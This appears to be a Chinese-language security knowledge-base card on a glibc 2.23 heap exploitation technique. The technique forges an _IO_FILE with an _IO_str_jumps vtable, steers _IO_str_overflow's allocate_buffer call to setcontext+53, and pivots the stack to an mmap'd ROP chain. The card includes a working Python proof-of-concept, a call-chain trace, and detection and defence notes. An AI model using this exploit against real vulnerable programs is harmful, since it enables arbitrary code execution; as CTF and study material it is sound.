---
id: binary-pwn-heap-io-str-overflow-allocate-buffer-rdi-newsize-setcontext-pivot
title: glibc 2.23 FSOP _IO_str_jumps overflow：buf_end 控 new_size 当 rdi，fp+0xe0 设 setcontext+53 迁栈到 mmap，借 __morecore 邻域做假 ucontext
type: scenario
domain: binary
path: binary/pwn/heap
technique: io-str-overflow-allocate-buffer-rdi-setcontext-pivot
tags:
- binary
- pwn
- heap
- glibc-2.23
- fsop
- io-list-all
- io-str-overflow
- setcontext
- stack-pivot
- morecore
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-16'
verification:
  verified_by: V1316
  verified_at: '2026-12-16T00:23:33+08:00'
  notes: 已对照原文核对：fake _IO_FILE 字段布局（write_ptr=0x7fffffffffffffff、buf_end=(__morecore-100)/2、vtable=_IO_file_jumps+0xc0、fp+0xe0=setcontext 原文偏移 293749）、_IO_list_all 与 __morecore-8 的 fastbin_index 越界写及 exit 触发与 EXP1 一致；已修正 _mode 低 32 位填充值笔误为 0xadddaaaa。glibc 2.23 为原文测试环境，未 set-versions。
url: /docs/binary/pwn/heap/binary-pwn-heap-io-str-overflow-allocate-buffer-rdi-newsize-setcontext-pivot/
draft: false
kb_aliases:
- _IO_str_overflow 控 rdi
- _allocate_buffer setcontext
- _IO_str_jumps 栈迁移
- buf_end 控 new_size
- IO_str_overflow 栈迁移
- __morecore 平衡 setcontext
---

## 一句话结论

glibc 2.23（无 vtable check）下把 `_IO_list_all` 指向伪造 `_IO_FILE`、vtable 设为 `_IO_str_jumps`，程序退出时 `_IO_flush_all_lockp` 会对其调用 `_IO_str_overflow`；它在通过 `_flags`/`_IO_USER_BUF`/pos 条件后执行 `(*((_IO_strfile *)fp)->_s._allocate_buffer)(new_size)`，而 `new_size = 2*(_IO_buf_end - _IO_buf_base) + 100` 就是被调函数的 `rdi`（可线性控制）。把 fp+0xe0 的 `_allocate_buffer` 设为 setcontext+53，并令 `_IO_buf_end = (morecore-100)/2` 使 `rdi = &__morecore - 8 - 0xa0`：`[rdi+0xa0]`（`__morecore-8` 槽，经 fastbin_index 越界写改成 mmap 地址）成为新 `rsp`，`[rdi+0xa8]`（`__morecore` 的值）作为过渡返回目标，栈即转到 mmap 上的 ROP。

## 原理

- **哪些条件让 `_IO_flush_all_lockp` 走到 overflow**：遍历 `_IO_list_all` 的每个 FILE 时需要 `fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base` 才调用 `_IO_OVERFLOW(fp, EOF)`。原文 fake FILE 取 `write_base=0`、`write_ptr=0x7fffffffffffffff`，并用填充值 `0xdadaddaaddddaaaa` 占满各字段——其中落在 `_mode`（+0xc0）的低 32 位 `0xadddaaaa` 为负数，从而 `_mode <= 0` 成立。
- **`_IO_str_overflow` 内部条件**：`_flags=0` 使 `_flags & _IO_NO_WRITES` 与 `_flags & _IO_USER_BUF(0x01)` 均为假；`flush_only = (c == EOF)`，`pos = _IO_write_ptr - _IO_write_base`；`pos >= _IO_blen(fp) + flush_only` 满足后进入扩容分支：`old_blen = _IO_buf_end - _IO_buf_base`，`new_size = 2*old_blen + 100`（需非负），然后 `new_buf = (*((_IO_strfile *) fp)->_s._allocate_buffer)(new_size)`。
- **fp+0xe0 是可控函数指针**：`_IO_FILE_plus` 是 `_IO_FILE`(0xd8)+vtable(8)，`_IO_strfile` 在其后扩展 `_s._allocate_buffer`/`_s._free_buffer`，所以 `_allocate_buffer` 正位于 fp+0xe0。原文 vtable 放 `_IO_str_jumps`（`_IO_file_jumps + 0xc0`，其 __overflow 槽为 `_IO_str_overflow`），fp+0xe0 放 setcontext+53。
- **用 buf_end 线性控制 rdi**：设 `_IO_buf_base = 0`、`_IO_buf_end = (X - 100)/2`，则 `new_size = X`，被调函数第一参数 rdi 就是任意 64 位值。原文取 `X = libc_base + sym('__morecore') - 8 - 0xa0`，于是 `rdi+0xa0 = __morecore-8`、`rdi+0xa8 = __morecore`。
- **setcontext+53 迁栈**：该段 gadget 先 `mov rsp, [rdi+0xa0]` 取新栈，之后 `mov rcx, [rdi+0xa8]; push rcx; ...; ret`。若先用 fastbin_index 越界写把 `__morecore-8` 槽写成 mmap+0x3000（那里已放 ROP），则 `rsp = mmap+0x3000`；`[rdi+0xa8]` 读到 `__morecore` 变量值（libc 的 `__default_morecore`），`push rcx; ret` 跳到它执行一次，其 epilogue `ret` 正好弹出新 `rsp` 上的 ROP 首项——原文称“中间的 rcx 可以用 __morecore 维持平衡”。
- **写原语搭配**：`_IO_list_all` 与 `__morecore-8` 两个目标都由「unsorted bin attack 放大 `global_max_fast` → free 超大 chunk 使 fastbin_index 越界把 chunk 堆地址写到 main_arena 外侧」完成；被写值就是事先布置好的 mmap+0x2000（fake FILE）与 mmap+0x3000（ROP）。

## 触发条件

- glibc 2.23（无 `_IO_vtable_check`）堆题，具备 UAF/编辑及 unsorted bin attack → `global_max_fast` → fastbin_index 越界写（或其它写堆地址原语）。
- 程序会调用 `exit()`/正常返回触发 `_IO_flush_all_lockp`（如原文输入选项让程序退出）。
- 存在地址已知的可控 mmap/堆区：放 fake FILE、ROP、以及 `__morecore-8` 槽指向的新栈。
- 目标 libc 中 `_IO_str_jumps`、setcontext+53、`__morecore` 等偏移按实际 libc 计算。

## 利用步骤

1. 先用 unsorted bin attack 把 `global_max_fast` 放大成 libc 指针（见关联卡）。
2. 在可控 mmap 区（原文 mmap+0x2000）构造 `_IO_FILE`：`_flags=0`、`write_base=0`、`write_ptr=0x7fffffffffffffff`、`buf_base=0`、`buf_end=(morecore-100)/2`、其余用 `0xdadaddaaddddaaaa` 填充（保证 `_mode<=0`）、`+0xd8=_IO_file_jumps+0xc0`（_IO_str_jumps）、`+0xe0=setcontext+53`。
3. 经 fastbin_index 越界写（如 free 一个 size 0x1411 的 chunk）把 mmap+0x2000 写入 `_IO_list_all`。
4. 预先在 mmap+0x3000 写好 ROP（如 pop rax/rdi/rsi/rdx + syscall open/read/write）；再用 fastbin_index 越界写（size 0x1121 的 chunk）把 mmap+0x3000 写入 `__morecore-8` 槽。
5. 触发程序退出：`_IO_flush_all_lockp` → fake FILE（`_IO_str_jumps` overflow）→ `_IO_str_overflow` → `_allocate_buffer(new_size)` = setcontext+53 → `rsp=mmap+0x3000` → ROP。

## PoC

```python
# 原文 fake _IO_FILE（glibc 2.23，morecore = libc_base + sym(__morecore) - 8 - 0xa0）
_IO_FILE = (p64(0) +                 # _flags = 0
            p64(0)*3 +               # read_ptr / read_end / read_base
            p64(0) +                 # write_base
            p64(0x7fffffffffffffff) +# write_ptr
            p64(0xdadaddaaddddaaaa) + # write_end（填充，同时使 _mode<0）
            p64(0) +                 # buf_base
            p64((morecore - 100) // 2) + # buf_end -> new_size(=rdi) = morecore
            p64(0xdadaddaaddddaaaa)*11 +
            p64(0) +
            p64(0xdadaddaaddddaaaa)*6 +
            p64(IO_str_j) +          # +0xd8 vtable = _IO_file_jumps + 0xc0
            p64(setcontext))         # +0xe0 _s._allocate_buffer = setcontext+53

edit(0x2008, p64(0x1411)); edit(0x3418, p64(0x21))
delete(0x2010)                       # fastbin_index 越界写: _IO_list_all = mmap+0x2000
edit(0x2000, _IO_FILE)

edit(0x3008, p64(0x1121)); edit(0x4128, p64(0x21))
delete(0x3010)                       # fastbin_index 越界写: __morecore-8 = mmap+0x3000
edit(0x3000, rop)                    # open/read/write ROP
p.sendline("A")                      # 触发 exit() -> _IO_flush_all_lockp
```

```text
new_size = 2*(_IO_buf_end - _IO_buf_base) + 100 = morecore
_IO_str_overflow -> (*_s._allocate_buffer)(new_size)  => setcontext(rdi=&__morecore-0xa8)
setcontext+53: rsp=[rdi+0xa0]=__morecore-8 槽 -> mmap+0x3000
              rcx=[rdi+0xa8]=__morecore 值 -> push; ret（过渡）-> ROP@mmap+0x3000
```

## 变体与关联

- 写 `_IO_list_all` 的经典链：[[binary-pwn-heap-house-of-orange-unsortedbin-io-list-all-fsop-system]]；_IO_str_jumps 其他 offset 用法：[[binary-pwn-heap-io-str-jumps-finish-free-buffer-system]]。
- `_IO_str_overflow` 另两种利用（malloc/memcpy 改 free_hook、stderr allocate_buffer call-rax gadget）：[[binary-pwn-heap-house-of-pig-io-str-overflow-tcache-stashing-freehook-system]]、[[binary-pwn-heap-house-of-corrosion-global-max-fast-stderr-iostr-overflow]]。
- fastbin_index 越界写原语：[[binary-pwn-heap-house-of-corrosion-fastbiny-oob-io-list-all-null-fp]]；largebin attack 版本：[[binary-pwn-heap-largebin-io-list-all-wide-file-setcontext-orw]]。
- 同文章其他利用：[[binary-pwn-heap-dl-open-hook-double-deref-setcontext-pivot]]、[[binary-pwn-heap-largebin-stdout-flags-heap-addr-writebase-nullbyte-leak]]。
- 边界：glibc 2.24+ vtable 校验、glibc 2.27+ FILE 布局变化后该构造需适配；无 exit/flush 触发路径、无法改 `__morecore-8` 或 `_IO_list_all` 时不可用。

## 检测与防御

- 检测：`_IO_list_all` 指向非 `_IO_2_1_stderr_` 链的堆/mmap 地址；`_IO_2_1_stdout_` 等之外出现带 `_IO_str_jumps` vtable 的伪造 FILE；`__morecore-8` 等 libc 数据槽被写成堆地址；`global_max_fast` 被放大（≥ chunk 尺寸）；退出时 `_IO_flush_all_lockp` 栈帧出现异常函数指针。
- 防御：升级 glibc 启用 vtable 校验；修复 UAF/越界写；对 libc 数据区（global_max_fast、_IO_list_all、hook 区）写入做完整性检查；监控堆外异常写事件。
